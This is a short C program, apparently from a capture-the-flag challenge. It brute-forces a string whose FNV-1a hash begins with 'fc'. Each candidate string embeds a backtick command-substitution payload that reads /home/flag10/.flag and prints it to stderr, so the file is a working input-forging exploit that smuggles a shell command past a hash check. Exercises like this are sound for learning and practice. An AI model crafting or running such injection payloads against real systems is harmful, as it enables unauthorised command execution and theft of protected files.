#include <stdio.h>
#include <stdint.h>
#include <inttypes.h>
#include <string.h>

uint32_t hash(const char *s)
{
    uint32_t h = 0x811c9dc5;

    while (*s)
    {
        h = h ^ (unsigned char)*s;
        h = h * 0x01000193;
        s++;
    }
    return h;
}

int main(void)
{
    char s[100];
    char hex[9];

    const char *prefix = "fc";

    for (int i = 0; i < 1000; i++)
    {
        sprintf(s, "`cat /home/flag10/.flag >&2 %d`", i);

        uint32_t h = hash(s);

        sprintf(hex, "%08" PRIx32, h);

        if (strncmp(hex, prefix, strlen(prefix)) == 0)
        {
            printf("String: %s\n", s);
            printf("Hash: %s\n", hex);
            return 0;
        }
    }
    return 0;
}

